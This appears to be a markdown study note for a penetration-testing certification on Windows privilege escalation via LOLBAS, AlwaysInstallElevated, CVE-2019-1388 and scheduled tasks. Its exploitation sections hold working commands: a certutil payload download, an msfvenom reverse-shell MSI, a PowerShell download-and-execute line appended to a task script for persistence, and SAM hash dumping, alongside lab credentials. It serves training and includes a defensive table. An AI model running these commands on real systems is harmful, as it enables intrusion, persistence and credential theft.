```markdown
---
tags:
  - cpts
  - penetration-testing
  - miscellaneous-techniques
date: "2023-10-05"
status: complete
difficulty: intermediate
---

# Miscellaneous Techniques

> **🎯 Objective:** Understand and apply advanced techniques for privilege escalation, including LOLBAS exploitation, policy misconfigurations, CVE-specific vulnerabilities, scheduled task abuse, and virtual disk mounting.

---

## 📋 Overview

**Miscellaneous techniques** encompass **LOLBAS exploitation**, **policy misconfigurations**, **CVE-specific vulnerabilities**, **scheduled task abuse**, and **virtual disk mounting** for hash extraction. These methods provide alternative privilege escalation vectors when standard techniques fail.

### Key Concepts:
- Living Off The Land Binaries (LOLBAS)
- Policy Misconfigurations
- CVE-Specific Vulnerabilities
- Scheduled Task Abuse
- Virtual Disk Mounting

---

## 🔍 Phase 1: Discovery & Enumeration

### Initial Reconnaissance
```bash
nmap -sC -sV <target_ip>
```

### Service-Specific Enumeration
```bash
crackmapexec smb <target_ip> -u htb-student -p HTB_@cademy_stdnt! --shares
```

---

## 💥 Phase 2: Vulnerability Identification

### Common Findings Matrix

| Finding | Impact | Severity |
|---|---|---|
| AlwaysInstallElevated policy misconfiguration | Allows standard users to install MSI packages with elevated privileges | High |
| CVE-2019-1388 vulnerability in Windows Certificate Dialog | Bypasses UAC and allows execution as SYSTEM | Critical |
| Weak permissions on scheduled tasks | Enables modification of task scripts by non-administrators | Medium |
| Virtual disk files containing sensitive data | Exposes complete filesystem copies for offline analysis | High |

### Misconfiguration Checklist
- [ ] AlwaysInstallElevated policy is enabled
- [ ] Scheduled tasks have weak permissions
- [ ] Virtual disk files are accessible without proper authorization

---

## ⚔️ Phase 3: Exploitation

### Attack Vector 1: LOLBAS Exploitation
```cmd
# Certutil file transfer:
certutil.exe -urlcache -split -f http://10.10.14.3:8080/shell.bat shell.bat

# Rundll32 DLL execution:
rundll32.exe shell32.dll,ShellExec_RunDLL cmd.exe
```

### Attack Vector 2: AlwaysInstallElevated Exploitation
```bash
# Generate malicious MSI with msfvenom:
msfvenom -p windows/shell_reverse_tcp lhost=10.10.14.3 lport=9443 -f msi > aie.msi

# Execute MSI with elevated privileges:
msiexec /i c:\users\htb-student\desktop\aie.msi /quiet /qn /norestart
```

### Attack Vector 3: CVE-2019-1388 Exploitation
```cmd
# Right-click hhupd.exe > Run as administrator
# Click "Show information about the publisher's certificate"
# Navigate to General tab and click hyperlink in "Issued by" field
# Browser opens as NT AUTHORITY\SYSTEM
```

---

## 🧠 Phase 4: Post-Exploitation

### Privilege Escalation Paths
```bash
# Extract password hashes from virtual disks:
secretsdump.py -sam SAM -security SECURITY -system SYSTEM LOCAL
```

### Persistence & Lateral Movement
```cmd
# Modify scheduled task scripts for persistence:
echo "powershell -c iex(new-object net.webclient).downloadstring('http://10.10.14.3/shell.ps1')" >> C:\Scripts\backup.ps1
```

---

## 🗺️ Exam Mental Model

```text
Miscellaneous Techniques
├── LOLBAS Exploitation
│   ├── Certutil File Transfer
│   └── Rundll32 DLL Execution
├── AlwaysInstallElevated Policy Misconfiguration
├── CVE-2019-1388 Vulnerability
└── Scheduled Task Abuse
    ├── Enumeration
    └── Script Modification
```

> [!SUCCESS] Miscellaneous Techniques Rule of Thumb
> Use LOLBAS binaries and policy misconfigurations to bypass security controls.

---

## 🛡️ Defensive Perspective

| Attack | Detection | Mitigation |
|---|---|---|
| LOLBAS binary usage outside normal context | Monitor for unexpected execution paths | Implement application allowlisting |
| MSI installations by standard users | Audit MSI installation logs | Disable AlwaysInstallElevated policy |
| Certificate dialog browser spawning | Monitor certificate dialog interactions | Patch CVE-2019-1388 and similar vulnerabilities |
| Virtual disk mounting activities | Monitor virtual disk access | Restrict virtual disk file permissions |

---

## 📚 Key Takeaways

> [!ABSTRACT] Must Remember
> 1. **LOLBAS binaries** provide trusted execution paths for malicious activities.
> 2. **AlwaysInstallElevated policy misconfiguration** enables reliable privilege escalation via MSI.
> 3. **CVE-2019-1388** demonstrates certificate dialog UAC bypass.
> 4. **Scheduled tasks with weak permissions** offer persistence opportunities.
> 5. **Virtual disk files** contain complete filesystem copies for offline analysis.

---

## 🔗 Related Topics

- [[LOLBAS]]
- [[Privilege-Escalation-Methods]]
- [[CVE-Vulnerabilities]]

---

## 🧪 Practice

- [ ] HTB Room: Miscellaneous Techniques
- [ ] CTF Challenge: LOLBAS Exploitation
- [ ] Reproduce exploit manually without tools
```